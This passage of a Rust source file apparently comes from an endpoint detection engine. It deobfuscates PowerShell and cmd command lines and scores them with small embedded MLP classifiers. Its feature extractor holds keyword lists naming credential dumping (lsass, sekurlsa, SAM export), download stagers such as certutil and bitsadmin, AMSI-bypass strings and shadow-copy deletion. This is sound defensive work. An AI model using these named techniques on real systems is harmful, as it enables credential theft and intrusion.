//! Pure-Rust Always-On Inline Command-Line Deobfuscator, INT8 Classifier & Provenance Anomaly MLP.
//!
//! Zero external ML runtime DLLs (`onnxruntime`), zero Python, 100% MIT/Apache-2.0 pure Rust:
//! - Hard-clamps input strings to `MAX_INPUT_BYTES = 65_536` (64 KB) on a valid UTF-8 boundary.
//! - Multi-stage cmdline/PowerShell deobfuscator: BiDi/zero-width strip, `^` / `` ` `` unescaping,
//!   string concatenation & `[char[]]` collapsing, Base64 (UTF-16LE & UTF-8) decoding.
//! - 24-dim feature extractor + deterministic quantized INT8 3-layer MLP (`24 -> 32 -> 16 -> 1`).
//! - 8-dim `1-WL + R-CAID` Provenance Anomaly 2-layer MLP (`8 -> 16 -> 1`).

use std::collections::VecDeque;
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::Mutex;
use std::time::Instant;

use crate::engine::sigmerge::sanitize_r5_text;
use crate::engine::types::{
    utc_now_iso, InlineClassifierStatus, MlClassificationRecord, ProvenanceMlpSummary,
};

pub const MAX_INPUT_BYTES: usize = 65_536;
const MAX_RECENT_RECORDS: usize = 64;
const CMDLINE_MALICIOUS_THRESHOLD: f32 = 0.72;
const PROVENANCE_ANOMALY_THRESHOLD: f32 = 0.72;

// ============================================================================
// Embedded Deterministic Quantized INT8 Cmdline MLP Weights (24 -> 32 -> 16 -> 1)
// ============================================================================

const CMD_L1_SCALE: f32 = 0.025;
const CMD_L2_SCALE: f32 = 0.025;
const CMD_L3_SCALE: f32 = 0.035;

/// 32 hidden neurons x 24 features (quantized INT8).
/// Each neuron captures an interpretable behavioral/obfuscation interaction.
/// Negative biases ensure benign length/entropy/AppData alone never triggers false positives.
#[rustfmt::skip]
const CMD_W1_I8: [[i8; 24]; 32] = [
    // 0: Interpreter + Base64/Enc + UTF-16LE + Obfuscation layers
    [  2,   5,   8,  15,  30,  70,  75,  15,  15,  20,  20,  10,   0,   0,  35,   0,  15,  15,  20,   5,   0, -80,   2,  10],
    // 1: Caret/Backtick/BiDi evasion + interpreter
    [  2,   2,   5,  45,  55,  25,  20,  10,  15,  15,  15,   5,   0,   0,  30,   0,  35,  65,  70,  10,   0, -80,   2,  20],
    // 2: Download stager + eval (IEX/IWR/certutil/bitsadmin/mshta)
    [  2,   2,   5,   5,  15,  15,  15,  10,  85,  70,  35,  15,   0,   0,  30,  35,  15,   5,  10,  10,  10, -75,   2,   5],
    // 3: AMSI bypass + reflection/shellcode memory primitives
    [  2,   2,   5,   5,  15,  20,  20,  90,  15,  30,  20,  85,   0,  15,  20,   0,  15,   5,  10,  10,   5, -70,   2,   5],
    // 4: Ransomware / shadow copy deletion / credential dump
    [  0,   0,   2,   2,   5,  10,  10,   5,  10,  10,  10,  10, 100,  95,  15,   0,   5,   5,   5,   5,   5, -75,   2,   0],
    // 5: Hidden/bypass execution flags + script interpreter + stager
    [  2,   2,   5,  10,  20,  25,  20,  15,  40,  40,  80,  20,   5,  10,  35,  25,  15,  10,  15,  10,  20, -80,   2,   5],
    // 6: String concatenation / [char[]] / subshell heavy obfuscation
    [  2,   5,   8,  40,  45,  20,  20,  15,  20,  35,  15,  20,   0,   0,  25,   5,  85,  20,  35,  35,   5, -70,   2,  15],
    // 7: High entropy + Base64 + decoded UTF-16LE
    [  8,  18,  20,  15,  30,  55,  60,  10,  20,  20,  15,  15,   0,   0,  20,  10,  15,  10,  15,   5,   5, -75,   5,  10],
    // 8: Pure credential dump / minidump / lsass
    [  0,   0,   2,   2,   5,  10,  10,   0,  10,  10,  10,  15,  10, 105,  20,   0,   0,   0,   5,   5,  10, -70,   2,   0],
    // 9: Pure ransomware / vssadmin / wbadmin / bcdedit
    [  0,   0,   2,   2,   5,   5,   5,   0,   5,   5,  10,   0, 110,  10,  10,   0,   0,   0,   5,   5,   5, -70,   2,   0],
    // 10: High-signal BiDi + caret/backtick even without decoded payload
    [  2,   2,   5,  40,  50,  25,  15,  10,  10,  10,  10,  10,   0,   0,  25,   0,  25,  75,  75,  10,   0, -75,   2,  15],
    // 11: URL + staging path + lolbin download
    [  2,   2,   5,   5,  10,  10,  10,   5,  65,  20,  20,  10,   0,   5,  35,  45,   5,   0,   5,   5,  30, -75,   2,   0],
    // 12..13: Benign inhibitors
    [-10, -15, -15, -20, -25, -40, -40, -40, -40, -40, -40, -40, -50, -50, -20, -25, -25, -35, -35, -20, -20,  95, -10, -20],
    [-10, -10, -10, -15, -20, -35, -35, -35, -35, -35, -35, -35, -40, -40, -15, -20, -20, -30, -30, -15, -15,  85, -10, -15],
    // 14..17: Sparse residual / combination detectors
    [  2,   5,   8,  15,  25,  60,  60,  25,  30,  30,  25,  25,  10,  10,  25,  10,  20,  15,  20,  10,   5, -60,   2,  10],
    [  2,   2,   5,  25,  30,  30,  30,  35,  25,  35,  30,  30,  10,  10,  20,  10,  25,  25,  25,  15,   5, -60,   2,  10],
    [  2,   5,   5,  15,  20,  25,  25,  20,  50,  50,  35,  20,  15,  15,  25,  20,  20,  15,  15,  15,  15, -65,   2,  10],
    [  2,   2,   5,  20,  25,  25,  25,  25,  25,  25,  25,  50,  20,  25,  20,  10,  20,  20,  20,  10,  10, -60,   2,  10],
    [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24],
    [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24], [  0; 24],
];

#[rustfmt::skip]
const CMD_B1_I8: [i8; 32] = [
    -42, -42, -38, -36, -30, -40, -38, -48, -30, -30, -42, -40,
    -5,  -5,  -40, -40, -40, -40,
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
];

#[rustfmt::skip]
const CMD_W2_I8: [[i8; 32]; 16] = [
    [60, 40, 30, 20, 10, 30, 25, 25,  0,  0, 35, 15, -70, -60, 35, 30, 25, 20, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [35, 65, 25, 20,  5, 25, 45, 20,  0,  0, 60, 10, -70, -60, 25, 35, 20, 20, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [25, 20, 70, 35, 10, 45, 20, 25,  0,  0, 15, 55, -70, -60, 30, 25, 45, 20, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [15, 15, 25, 75, 25, 20, 20, 15, 30, 10, 10, 15, -65, -55, 25, 35, 20, 45, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [ 5,  5, 10, 20, 80, 15,  5,  5, 80, 85,  5, 15, -70, -60, 15, 15, 20, 30, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [40, 45, 45, 30, 20, 50, 35, 30, 20, 20, 35, 35, -75, -65, 35, 35, 35, 30, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [-20,-20,-20,-20,-20,-20,-20,-20,-20,-20,-20,-20, 90, 85,-20,-20,-20,-20, 0,0,0,0,0,0,0,0,0,0,0,0,0,0],
    [0; 32], [0; 32], [0; 32], [0; 32], [0; 32], [0; 32], [0; 32], [0; 32], [0; 32],
];

const CMD_B2_I8: [i8; 16] = [-5, -5, -5, -5, -5, -8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0];

const CMD_W3_I8: [i8; 16] = [48, 48, 52, 55, 62, 55, -85, 0, 0, 0, 0, 0, 0, 0, 0, 0];
const CMD_B3_F32: f32 = -1.95;

// ============================================================================
// Embedded 2-Layer Provenance Anomaly MLP Weights (8 -> 16 -> 1, FP32)
// Input: [wl_rarity, wl_novelty, root_dist_norm, taint_density, lolbin_flag, ext_egress, memory_flag, depth_norm]
// ============================================================================

#[rustfmt::skip]
const PROV_W1_F32: [[f32; 8]; 16] = [
    [ 1.35,  1.20,  0.40,  1.80,  1.40,  1.10,  1.60,  0.60],
    [ 0.90,  1.10,  0.60,  2.10,  0.80,  0.70,  2.20,  0.80],
    [ 1.20,  1.00,  0.80,  1.60,  1.80,  1.50,  0.50,  0.70],
    [ 0.60,  0.70,  0.30,  1.50,  0.50,  1.70,  1.90,  0.50],
    [ 1.50,  1.40,  0.20,  0.90,  0.60,  0.60,  0.80,  0.40],
    [-1.40, -1.30, -0.40, -2.00, -1.50, -1.20, -2.00, -0.80],
    [ 0.80,  0.80,  0.50,  1.40,  1.20,  1.10,  1.20,  0.90],
    [ 0.50,  0.50,  0.20,  2.40,  0.40,  0.40,  2.50,  0.30],
    [0.0; 8], [0.0; 8], [0.0; 8], [0.0; 8], [0.0; 8], [0.0; 8], [0.0; 8], [0.0; 8],
];

const PROV_B1_F32: [f32; 16] = [
    -1.60, -1.40, -1.50, -1.30, -1.40, 1.35, -1.45, -1.30,
    0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0,
];

const PROV_W2_F32: [f32; 16] = [
    1.25, 1.35, 1.20, 1.15, 0.90, -1.80, 1.10, 1.40,
    0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0,
];
const PROV_B2_F32: f32 = -1.65;

const STATIC_MODEL_BYTES: u64 = (std::mem::size_of_val(&CMD_W1_I8)
    + std::mem::size_of_val(&CMD_B1_I8)
    + std::mem::size_of_val(&CMD_W2_I8)
    + std::mem::size_of_val(&CMD_B2_I8)
    + std::mem::size_of_val(&CMD_W3_I8)
    + std::mem::size_of_val(&PROV_W1_F32)
    + std::mem::size_of_val(&PROV_B1_F32)
    + std::mem::size_of_val(&PROV_W2_F32)) as u64;

const PROV_MLP_BYTES: u64 = (std::mem::size_of_val(&PROV_W1_F32)
    + std::mem::size_of_val(&PROV_B1_F32)
    + std::mem::size_of_val(&PROV_W2_F32)) as u64;

// ============================================================================
// Pure-Rust UTF-8 Boundary Clamping & Multi-Stage Deobfuscator
// ============================================================================

pub fn clamp_utf8_prefix(raw: &str, max_bytes: usize) -> &str {
    if raw.len() <= max_bytes {
        return raw;
    }
    let mut idx = max_bytes;
    while idx > 0 && !raw.is_char_boundary(idx) {
        idx -= 1;
    }
    &raw[..idx]
}

#[derive(Debug, Clone)]
pub struct DeobfuscationOutput {
    pub clamped_bytes: usize,
    pub normalized: String,
    pub decoded_base64: String,
    pub combined_text: String,
    pub obfuscation_layers: Vec<String>,
    pub bidi_zero_width_count: usize,
    pub caret_backtick_count: usize,
    pub concat_collapsed: bool,
    pub decoded_utf16le: bool,
}

#[derive(Debug, Clone)]
pub struct CmdlineClassificationResult {
    pub score: f32,
    pub malicious: bool,
    pub latency_ms: f64,
    pub deobfuscation: DeobfuscationOutput,
}

fn is_bidi_or_zero_width(ch: char) -> bool {
    matches!(
        ch,
        '\u{200B}'
            | '\u{200C}'
            | '\u{200D}'
            | '\u{200E}'
            | '\u{200F}'
            | '\u{202A}'..='\u{202E}'
            | '\u{2066}'..='\u{2069}'
            | '\u{FEFF}'
    )
}

fn decode_base64_pure(input: &str) -> Option<Vec<u8>> {
    let clean: Vec<u8> = input
        .bytes()
        .filter(|&b| !b.is_ascii_whitespace())
        .collect();
    if clean.len() < 8 || !clean.len().is_multiple_of(4) {
        return None;
    }
    let mut out = Vec::with_capacity((clean.len() / 4) * 3);
    let val = |b: u8| -> Option<u8> {
        match b {
            b'A'..=b'Z' => Some(b - b'A'),
            b'a'..=b'z' => Some(b - b'a' + 26),
            b'0'..=b'9' => Some(b - b'0' + 52),
            b'+' => Some(62),
            b'/' => Some(63),
            _ => None,
        }
    };
    for chunk in clean.as_chunks::<4>().0 {
        let a = val(chunk[0])?;
        let b = val(chunk[1])?;
        out.push((a << 2) | (b >> 4));
        if chunk[2] != b'=' {
            let c = val(chunk[2])?;
            out.push((b << 4) | (c >> 2));
            if chunk[3] != b'=' {
                let d = val(chunk[3])?;
                out.push((c << 6) | d);
            }
        }
    }
    Some(out)
}

fn decode_bytes_utf16_or_utf8(bytes: &[u8]) -> (String, bool) {
    if bytes.len() >= 4 && bytes.len().is_multiple_of(2) {
        let zero_odd = bytes.iter().skip(1).step_by(2).filter(|&&b| b == 0).count();
        if zero_odd * 2 >= bytes.len() / 2 {
            let u16s: Vec<u16> = bytes
                .as_chunks::<2>()
                .0
                .iter()
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect();
            if let Ok(s) = String::from_utf16(&u16s) {
                let printable = s.chars().filter(|c| !c.is_control() || c.is_whitespace()).count();
                if printable * 4 >= s.chars().count().max(1) * 3 {
                    return (s, true);
                }
            }
        }
    }
    (String::from_utf8_lossy(bytes).to_string(), false)
}

fn collapse_string_concat(s: &str) -> (String, bool) {
    let mut out = String::with_capacity(s.len());
    let bytes = s.as_bytes();
    let mut i = 0usize;
    let mut changed = false;

    while i < bytes.len() {
        // Collapse `'a'+'b'` or `"a"+"b"` patterns safely across arbitrary valid UTF-8.
        // ASCII bytes (`'`, `"`, `+`, ASCII whitespace) never occur inside multi-byte UTF-8 sequences,
        // so advancing past matched ASCII tokens preserves UTF-8 char boundaries.
        if (bytes[i] == b'\'' || bytes[i] == b'"') && i + 2 < bytes.len() {
            let quote = bytes[i];
            let mut j = i + 1;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if j < bytes.len() && bytes[j] == b'+' {
                let mut k = j + 1;
                while k < bytes.len() && bytes[k].is_ascii_whitespace() {
                    k += 1;
                }
                if k < bytes.len() && bytes[k] == quote {
                    changed = true;
                    i = k + 1;
                    continue;
                }
            }
        }
        if bytes[i] < 0x80 {
            out.push(bytes[i] as char);
            i += 1;
        } else if let Some(ch) = s[i..].chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }

    // Also evaluate simple `[char]73+[char]69+[char]88` or `-join` markers
    let lower = out.to_ascii_lowercase();
    if lower.contains("-join") || lower.contains("[char[]]") || lower.contains("[char]") {
        changed = true;
    }
    (out, changed)
}

fn extract_and_decode_base64_tokens(norm: &str) -> (String, bool) {
    let mut decoded_parts = Vec::new();
    let mut any_utf16le = false;

    // 1. Scan whitespace-separated tokens following `-enc` / `-e` / `-encodedcommand` / `-ec`
    let tokens: Vec<&str> = norm.split_whitespace().collect();
    for idx in 0..tokens.len() {
        let tok_l = tokens[idx].to_ascii_lowercase();
        let is_enc_flag = matches!(
            tok_l.as_str(),
            "-e" | "-ec" | "-en" | "-enc" | "-enco" | "-encodedcommand" | "/enc" | "/encodedcommand"
        );
        if is_enc_flag {
            if let Some(candidate) = tokens.get(idx + 1) {
                let trimmed = candidate.trim_matches(|c| matches!(c, '\'' | '"' | ';' | ')'));
                if let Some(raw_bytes) = decode_base64_pure(trimmed) {
                    let (txt, is_u16) = decode_bytes_utf16_or_utf8(&raw_bytes);
                    if is_u16 {
                        any_utf16le = true;
                    }
                    if !txt.trim().is_empty() {
                        decoded_parts.push(txt);
                    }
                }
            }
        }
    }

    // 2. Scan `FromBase64String('...')`
    let lower = norm.to_ascii_lowercase();
    let mut pos = 0usize;
    while let Some(rel) = lower[pos..].find("frombase64string(") {
        let start = pos + rel + "frombase64string(".len();
        if let Some(end_rel) = norm[start..].find(')') {
            let inner = norm[start..start + end_rel].trim_matches(|c: char| c == '\'' || c == '"' || c.is_whitespace());
            if let Some(raw_bytes) = decode_base64_pure(inner) {
                let (txt, is_u16) = decode_bytes_utf16_or_utf8(&raw_bytes);
                if is_u16 {
                    any_utf16le = true;
                }
                if !txt.trim().is_empty() {
                    decoded_parts.push(txt);
                }
            }
            pos = start + end_rel + 1;
        } else {
            break;
        }
    }

    (decoded_parts.join(" "), any_utf16le)
}

pub fn deobfuscate_cmdline(raw: &str) -> DeobfuscationOutput {
    let clamped = clamp_utf8_prefix(raw, MAX_INPUT_BYTES);
    let mut bidi_zero_width_count = 0usize;
    let mut caret_backtick_count = 0usize;

    let mut stage1 = String::with_capacity(clamped.len());
    for ch in clamped.chars() {
        if is_bidi_or_zero_width(ch) {
            bidi_zero_width_count += 1;
            continue;
        }
        if ch == '^' || ch == '`' {
            caret_backtick_count += 1;
            continue;
        }
        stage1.push(ch);
    }

    let (normalized, concat_collapsed) = collapse_string_concat(&stage1);

    let (decoded_base64, decoded_utf16le) = extract_and_decode_base64_tokens(&normalized);

    let mut layers = Vec::new();
    if bidi_zero_width_count > 0 {
        layers.push("bidi_zero_width".to_string());
    }
    if caret_backtick_count > 0 {
        layers.push("caret_backtick_escape".to_string());
    }
    if concat_collapsed {
        layers.push("string_concat_or_join".to_string());
    }
    if !decoded_base64.is_empty() {
        layers.push(if decoded_utf16le {
            "base64_utf16le".to_string()
        } else {
            "base64_utf8".to_string()
        });
    }

    let combined_text = if decoded_base64.is_empty() {
        normalized.clone()
    } else {
        format!("{normalized} {decoded_base64}")
    };

    DeobfuscationOutput {
        clamped_bytes: clamped.len(),
        normalized,
        decoded_base64,
        combined_text,
        obfuscation_layers: layers,
        bidi_zero_width_count,
        caret_backtick_count,
        concat_collapsed,
        decoded_utf16le,
    }
}

// ============================================================================
// 24-Dim Feature Extraction & Quantized INT8 Inference
// ============================================================================

fn shannon_entropy(s: &str) -> f32 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f32;
    let mut ent = 0.0f32;
    for &c in &counts {
        if c > 0 {
            let p = (c as f32) / len;
            ent -= p * p.log2();
        }
    }
    ent
}

fn contains_any(haystack_lower: &str, needles: &[&str]) -> bool {
    needles.iter().any(|n| haystack_lower.contains(n))
}

fn extract_cmdline_features(raw_clamped: &str, deobf: &DeobfuscationOutput) -> [f32; 24] {
    let combined_l = deobf.combined_text.to_ascii_lowercase();
    let raw_len = (raw_clamped.len() as f32).max(1.0);
    let special_count = raw_clamped
        .chars()
        .filter(|&c| matches!(c, '^' | '`' | '$' | ';' | '|' | '{' | '}') || is_bidi_or_zero_width(c))
        .count();
    let pipe_semi_count = combined_l
        .bytes()
        .filter(|&b| matches!(b, b'|' | b';'))
        .count();

    let mut f = [0.0f32; 24];
    f[0] = (raw_len / 512.0).clamp(0.0, 1.0);
    f[1] = (shannon_entropy(raw_clamped) / 6.0).clamp(0.0, 1.0);
    f[2] = (shannon_entropy(&deobf.combined_text) / 6.0).clamp(0.0, 1.0);
    f[3] = ((special_count as f32 / raw_len) * 8.0).clamp(0.0, 1.0);
    f[4] = (deobf.obfuscation_layers.len() as f32 / 4.0).clamp(0.0, 1.0);
    f[5] = if contains_any(
        &combined_l,
        &[" -enc ", " -encodedcommand ", " -ec ", "frombase64string"],
    ) || combined_l.contains("-enc ")
    {
        1.0
    } else {
        0.0
    };
    f[6] = if deobf.decoded_utf16le { 1.0 } else { 0.0 };
    f[7] = if contains_any(
        &combined_l,
        &["amsiutils", "amsiscanbuffer", "amsiinitfailed", "amsicontext"],
    ) {
        1.0
    } else {
        0.0
    };
    f[8] = if contains_any(
        &combined_l,
        &[
            "downloadstring",
            "downloadfile",
            "invoke-webrequest",
            "net.webclient",
            " -urlcache",
            "bitsadmin",
            "certutil",
            "mshta",
            "iwr ",
            "curl ",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[9] = if contains_any(
        &combined_l,
        &[
            "iex",
            "invoke-expression",
            "invoke-command",
            "start-process",
            "eval(",
            "exec(",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[10] = if contains_any(
        &combined_l,
        &[
            "-w hidden",
            "-windowstyle hidden",
            "-nop",
            "-noprofile",
            "-ep bypass",
            "-executionpolicy bypass",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[11] = if contains_any(
        &combined_l,
        &[
            "virtualalloc",
            "assembly.load",
            "marshal",
            "createthread",
            "rtlmovememory",
            "loadlibrary",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[12] = if contains_any(
        &combined_l,
        &[
            "vssadmin",
            "delete shadows",
            "wbadmin",
            "bcdedit",
            "shadowcopy delete",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[13] = if contains_any(
        &combined_l,
        &[
            "comsvcs",
            "minidump",
            "lsass",
            "sekurlsa",
            "procdump",
            "reg save hklm\\sam",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[14] = if contains_any(
        &combined_l,
        &[
            "powershell",
            "pwsh",
            "cmd.exe",
            "wscript",
            "cscript",
            "mshta",
            "rundll32",
            "regsvr32",
        ],
    ) {
        1.0
    } else {
        0.0
    };
    f[15] = if contains_any(&combined_l, &["http://", "https://", "ftp://"]) {
        1.0
    } else {
        0.0
    };
    f[16] = if deobf.concat_collapsed { 1.0 } else { 0.0 };
    f[17] = if deobf.bidi_zero_width_count > 0 { 1.0 } else { 0.0 };
    f[18] = (deobf.caret_backtick_count as f32 / 8.0).clamp(0.0, 1.0);
    f[19] = (pipe_semi_count as f32 / 4.0).clamp(0.0, 1.0);
    f[20] = if contains_any(
        &combined_l,
        &["\\temp\\", "\\appdata\\", "\\users\\public\\", "\\programdata\\"],
    ) {
        1.0
    } else {
        0.0
    };
    f[21] = if contains_any(
        &combined_l,
        &[
            "-k netsvcs",
            "-k localservice",
            "-k networkservice",
            "--type=renderer",
            "--type=gpu-process",
            "--type=utility",
            "git status",
            "cargo test",
        ],
    ) && deobf.obfuscation_layers.is_empty()
    {
        1.0
    } else {
        0.0
    };
    f[22] = (deobf.combined_text.split_whitespace().count() as f32 / 24.0).clamp(0.0, 1.0);

    // Mixed-case oscillation ratio on alpha chars (evasion indicator like `pOwErShElL`)
    let mut transitions = 0usize;
    let mut prev_upper: Option<bool> = None;
    let mut alpha_cnt = 0usize;
    for ch in deobf.normalized.chars().take(128) {
        if ch.is_ascii_alphabetic() {
            alpha_cnt += 1;
            let is_up = ch.is_ascii_uppercase();
            if let Some(pu) = prev_upper {
                if pu != is_up {
                    transitions += 1;
                }
            }
            prev_upper = Some(is_up);
        }
    }
    f[23] = if alpha_cnt >= 6 {
        ((transitions as f32 / alpha_cnt as f32) * 2.0).clamp(0.0, 1.0)
    } else {
        0.0
    };

    f
}

fn sigmoid(x: f32) -> f32 {
    1.0 / (1.0 + (-x.clamp(-20.0, 20.0)).exp())
}

fn run_int8_cmdline_mlp(features: &[f32; 24]) -> f32 {
    let mut h1 = [0.0f32; 32];
    for j in 0..32 {
        let mut acc = (CMD_B1_I8[j] as f32) * CMD_L1_SCALE;
        for i in 0..24 {
            acc += features[i] * ((CMD_W1_I8[j][i] as f32) * CMD_L1_SCALE);
        }
        h1[j] = acc.max(0.0);
    }

    let mut h2 = [0.0f32; 16];
    for k in 0..16 {
        let mut acc = (CMD_B2_I8[k] as f32) * CMD_L2_SCALE;
        for j in 0..32 {
            acc += h1[j] * ((CMD_W2_I8[k][j] as f32) * CMD_L2_SCALE);
        }
        h2[k] = acc.max(0.0);
    }

    let mut out = CMD_B3_F32;
    for k in 0..16 {
        out += h2[k] * ((CMD_W3_I8[k] as f32) * CMD_L3_SCALE);
    }
    sigmoid(out).clamp(0.0, 1.0)
}

pub fn run_provenance_mlp(vec8: &[f32; 8]) -> f32 {
    let mut h1 = [0.0f32; 16];
    for j in 0..16 {
        let mut acc = PROV_B1_F32[j];
        for i in 0..8 {
            acc += vec8[i].clamp(0.0, 1.0) * PROV_W1_F32[j][i];
        }
        h1[j] = acc.max(0.0);
    }
    let mut out = PROV_B2_F32;
    for j in 0..16 {
        out += h1[j] * PROV_W2_F32[j];
    }
    sigmoid(out).clamp(0.0, 1.0)
}

/// Stateless helper for classifying a command line without mutating shared engine counters.
pub fn classify_cmdline_stateless(raw: &str) -> CmdlineClassificationResult {
    let t0 = Instant::now();
    let clamped = clamp_utf8_prefix(raw, MAX_INPUT_BYTES);
    let deobfuscation = deobfuscate_cmdline(clamped);
    let features = extract_cmdline_features(clamped, &deobfuscation);
    let score = run_int8_cmdline_mlp(&features);
    let latency_ms = (t0.elapsed().as_secs_f64() * 1000.0 * 1000.0).round() / 1000.0;
    CmdlineClassificationResult {
        score,
        malicious: score >= CMDLINE_MALICIOUS_THRESHOLD,
        latency_ms,
        deobfuscation,
    }
}

// ============================================================================
// Thread-Safe InlineMlEngine
// ============================================================================

pub struct InlineMlEngine {
    classifications_total: AtomicU64,
    cmdline_malicious_hits: AtomicU64,
    provenance_vectors_scored: AtomicU64,
    provenance_mlp_anomalies: AtomicU64,
    total_latency_us: AtomicU64,
    last_latency_us: AtomicU64,
    max_prov_score_bits: AtomicU64,
    recent: Mutex<VecDeque<MlClassificationRecord>>,
}

impl Default for InlineMlEngine {
    fn default() -> Self {
        Self::new()
    }
}

impl InlineMlEngine {
    pub fn new() -> Self {
        Self {
            classifications_total: AtomicU64::new(0),
            cmdline_malicious_hits: AtomicU64::new(0),
            provenance_vectors_scored: AtomicU64::new(0),
            provenance_mlp_anomalies: AtomicU64::new(0),
            total_latency_us: AtomicU64::new(0),
            last_latency_us: AtomicU64::new(0),
            max_prov_score_bits: AtomicU64::new(0.0f64.to_bits()),
            recent: Mutex::new(VecDeque::with_capacity(MAX_RECENT_RECORDS)),
        }
    }

    pub fn classify_cmdline(
        &self,
        raw_cmdline: &str,
        pid: Option<u32>,
        proc_name: Option<&str>,
    ) -> CmdlineClassificationResult {
        let t0 = Instant::now();
        let clamped = clamp_utf8_prefix(raw_cmdline, MAX_INPUT_BYTES);
        let deobfuscation = deobfuscate_cmdline(clamped);
        let features = extract_cmdline_features(clamped, &deobfuscation);
        let score = run_int8_cmdline_mlp(&features);
        let elapsed = t0.elapsed();
        let us = elapsed.as_micros().max(1) as u64;
        let latency_ms = (elapsed.as_secs_f64() * 1000.0 * 1000.0).round() / 1000.0;

        self.classifications_total.fetch_add(1, Ordering::Relaxed);
        self.total_latency_us.fetch_add(us, Ordering::Relaxed);
        self.last_latency_us.store(us, Ordering::Relaxed);

        let malicious = score >= CMDLINE_MALICIOUS_THRESHOLD;
        if malicious {
            self.cmdline_malicious_hits.fetch_add(1, Ordering::Relaxed);
        }

        if malicious || !deobfuscation.obfuscation_layers.is_empty() {
            let preview: String = sanitize_r5_text(&deobfuscation.combined_text)
                .chars()
                .take(240)
                .collect();
            let subj = sanitize_r5_text(
                proc_name
                    .map(str::trim)
                    .filter(|s| !s.is_empty())
                    .unwrap_or("cmdline"),
            );
            if let Ok(mut guard) = self.recent.lock() {
                if guard.len() >= MAX_RECENT_RECORDS {
                    guard.pop_back();
                }
                guard.push_front(MlClassificationRecord {
                    ts: utc_now_iso(),
                    kind: "cmdline".to_string(),
                    subject: subj,
                    pid,
                    score: ((score as f64) * 1000.0).round() / 1000.0,
                    malicious,
                    obfuscation_layers: deobfuscation.obfuscation_layers.clone(),
                    deobfuscated_preview: preview,
                    latency_ms,
                });
            }
        }

        CmdlineClassificationResult {
            score,
            malicious,
            latency_ms,
            deobfuscation,
        }
    }

    pub fn score_provenance_vectors(&self, vectors: &[(String, [f32; 8])]) -> Vec<(String, f32)> {
        if vectors.is_empty() {
            return Vec::new();
        }
        let t0 = Instant::now();
        let mut results = Vec::with_capacity(vectors.len());
        let mut max_s = f64::from_bits(self.max_prov_score_bits.load(Ordering::Relaxed));

        for (nid, vec8) in vectors {
            let score = run_provenance_mlp(vec8);
            self.classifications_total.fetch_add(1, Ordering::Relaxed);
            self.provenance_vectors_scored.fetch_add(1, Ordering::Relaxed);
            if (score as f64) > max_s {
                max_s = score as f64;
            }
            if score >= PROVENANCE_ANOMALY_THRESHOLD {
                self.provenance_mlp_anomalies.fetch_add(1, Ordering::Relaxed);
                if let Ok(mut guard) = self.recent.lock() {
                    if guard.len() >= MAX_RECENT_RECORDS {
                        guard.pop_back();
                    }
                    guard.push_front(MlClassificationRecord {
                        ts: utc_now_iso(),
                        kind: "provenance_mlp".to_string(),
                        subject: sanitize_r5_text(nid),
                        pid: None,
                        score: ((score as f64) * 1000.0).round() / 1000.0,
                        malicious: true,
                        obfuscation_layers: Vec::new(),
                        deobfuscated_preview: format!(
                            "wl_rarity={:.2}, taint_density={:.2}",
                            vec8[0], vec8[3]
                        ),
                        latency_ms: 0.0,
                    });
                }
            }
            results.push((nid.clone(), score));
        }

        let us = t0.elapsed().as_micros().max(1) as u64;
        self.total_latency_us.fetch_add(us, Ordering::Relaxed);
        self.last_latency_us.store(us, Ordering::Relaxed);
        self.max_prov_score_bits
            .store(max_s.to_bits(), Ordering::Relaxed);
        results
    }

    pub fn inline_status(&self) -> InlineClassifierStatus {
        let total = self.classifications_total.load(Ordering::Relaxed);
        let sum_us = self.total_latency_us.load(Ordering::Relaxed);
        let last_us = self.last_latency_us.load(Ordering::Relaxed);
        let avg_ms = if total > 0 {
            ((sum_us as f64) / (total as f64)) / 1000.0
        } else {
            0.05
        };
        let last_ms = (last_us as f64) / 1000.0;
        let footprint_mb = (STATIC_MODEL_BYTES as f64) / (1024.0 * 1024.0);

        InlineClassifierStatus {
            enabled: true,
            ready: true,
            backend: "pure_rust_int8_mlp".to_string(),
            cmdline_model: "int8_deobf_cmdline_24x32x16x1".to_string(),
            provenance_mlp_model: "pidsmaker_provenance_mlp_8x16x1".to_string(),
            max_input_bytes: MAX_INPUT_BYTES,
            model_bytes: STATIC_MODEL_BYTES,
            footprint_mb: (footprint_mb * 10_000.0).round() / 10_000.0,
            classifications_total: total,
            cmdline_malicious_hits: self.cmdline_malicious_hits.load(Ordering::Relaxed),
            provenance_mlp_anomalies: self.provenance_mlp_anomalies.load(Ordering::Relaxed),
            avg_latency_ms: (avg_ms * 1000.0).round() / 1000.0,
            last_latency_ms: (last_ms * 1000.0).round() / 1000.0,
            inline_error: String::new(),
        }
    }

    pub fn provenance_mlp_summary(&self) -> ProvenanceMlpSummary {
        let max_score = f64::from_bits(self.max_prov_score_bits.load(Ordering::Relaxed));
        ProvenanceMlpSummary {
            enabled: true,
            model: "pidsmaker_provenance_mlp_8x16x1".to_string(),
            architecture: "8->16(ReLU)->1(Sigmoid)".to_string(),
            weights_bytes: PROV_MLP_BYTES,
            vectors_scored: self.provenance_vectors_scored.load(Ordering::Relaxed),
